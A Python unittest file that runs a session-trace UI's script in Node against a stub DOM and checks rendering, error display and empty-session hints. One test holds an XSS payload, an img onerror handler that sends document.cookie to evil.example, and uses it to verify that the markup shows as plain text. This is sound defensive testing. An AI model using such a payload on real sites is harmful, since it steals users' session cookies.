from __future__ import annotations

import json
import shutil
import subprocess
import unittest
from typing import Any, Dict, Mapping

from mitl import ui

NODE = shutil.which("node")

DOM_STUB = r"""
class StubNode {
  constructor(tag) { this.tag = tag; this.children = []; }
  append(...items) {
    for (const item of items) this.children.push(item instanceof StubNode ? item : String(item));
  }
  replaceChildren(...items) { this.children = []; this.append(...items); }
  set textContent(value) { this.children = [String(value)]; }
  get textContent() { return this.children.map(c => typeof c === "string" ? c : c.textContent).join(""); }
}
const nodes = {sessions: new StubNode("div"), title: new StubNode("h2"), content: new StubNode("div")};
const created = [];
globalThis.Node = StubNode;
globalThis.document = {
  createElement(tag) { const n = new StubNode(tag); created.push(n); return n; },
  getElementById(id) { return nodes[id]; },
};
globalThis.fetch = async (path) => {
  const answer = ANSWERS[path];
  return {ok: answer.status === 200, status: answer.status, json: async () => answer.body};
};
function find(node, tag) {
  const below = node.children.filter(c => typeof c !== "string").flatMap(c => find(c, tag));
  return node.tag === tag ? [node, ...below] : below;
}
"""

DRIVER = r"""
(async () => {
  await loadSessions();
  const button = find(nodes.sessions, "button")[0];
  if (button) await loadSession(button.textContent);
  console.log(JSON.stringify({
    sessions: nodes.sessions.textContent, title: nodes.title.textContent, content: nodes.content.textContent,
    tags: [...new Set(created.map(n => n.tag))].sort(), cards: find(nodes.content, "div").filter(d => d.className === "card").length,
  }));
})();
"""

KEY = "claude-code-k"
XSS = '<img src=x onerror="fetch(\'https://evil.example/\'+document.cookie)">'


def _render(answers: Mapping[str, Any]) -> Dict[str, Any]:
    script = ui.HTML_PAGE.split("<script>", 1)[1].split("</script>", 1)[0]
    source = f"const ANSWERS = {json.dumps(answers)};\n{DOM_STUB}\n{script}\n{DRIVER}"
    run = subprocess.run([str(NODE), "-e", source], capture_output=True, text=True, timeout=30)
    if run.returncode != 0:
        raise AssertionError(run.stderr)
    return json.loads(run.stdout.strip().splitlines()[-1])


def _ok(body: Any) -> Dict[str, Any]:
    return {"status": 200, "body": body}


TRACES = [
    {"id": "tr_1", "state": "open", "kind_of_work": "code-review", "phase": "explore",
     "moves": [{"id": "mv_1", "kind": "development", "practice": "generate_first", "status": "pending",
                "text": "Say what you expect first."}],
     "annotations": [{"type": "decision", "by": "recommender@1", "body": {"why": "skipped hypothesis", "rejected": [{"p": "x"}]}}]},
    {"id": "tr_2", "state": "closed", "kind_of_work": None, "phase": None, "moves": [], "annotations": []},
]
RECORD = {"template": "software-engineering", "cells": [{"cell": "hypothesis", "level": "adequate", "weight": 3.0, "readings": 1,
                                                        "settled": True}],
          "uptake": [], "kinds": [{"kind": "design", "role": "author", "traces": 2, "zombies": 1}]}


@unittest.skipIf(NODE is None, "node is not installed")
class PageRenderTest(unittest.TestCase):
    def answers(self, traces: Any = None, record: Any = None) -> Dict[str, Any]:
        return {
            "/api/sessions": _ok({"sessions": [{"key": KEY, "on": True, "updated": 1.0}]}),
            f"/api/sessions/{KEY}/traces": traces or _ok({"traces": TRACES}),
            f"/api/sessions/{KEY}/record": record or _ok({"record": RECORD}),
        }

    def test_renders_every_trace_card_with_its_moves_reasoning_and_the_record(self):
        page = _render(self.answers())

        self.assertEqual(page["title"], f"Session {KEY}")
        self.assertEqual(page["cards"], 2)
        for expected in ("Traces: 2", "tr_1", "code-review", "Say what you expect first.", "generate_first", "decision",
                         "recommender@1", "skipped hypothesis", '[{"p":"x"}]', "No moves yet", "Your record for software-engineering",
                         "hypothesis", "adequate", "Accepted without engagement"):
            self.assertIn(expected, page["content"])
        self.assertNotIn("[object", page["content"])
        self.assertNotIn("undefined", page["content"])

    def test_shows_model_written_markup_as_text(self):
        traces = [{**TRACES[0], "kind_of_work": XSS, "moves": [{**TRACES[0]["moves"][0], "text": XSS}]}]

        page = _render(self.answers(traces=_ok({"traces": traces})))

        self.assertEqual(page["content"].count(XSS), 2)
        self.assertNotIn("img", page["tags"])

    def test_shows_each_failure_and_still_renders_what_loaded(self):
        page = _render(self.answers(record={"status": 503, "body": {"error": "MITL runtime unavailable: down. Run `mitl setup`."}}))

        self.assertIn("Record: MITL runtime unavailable: down. Run `mitl setup`.", page["content"])
        self.assertIn("Traces: 2", page["content"])

    def test_tells_a_new_person_how_to_start_a_session(self):
        page = _render({"/api/sessions": _ok({"sessions": []})})

        self.assertIn("/mitl on", page["sessions"])
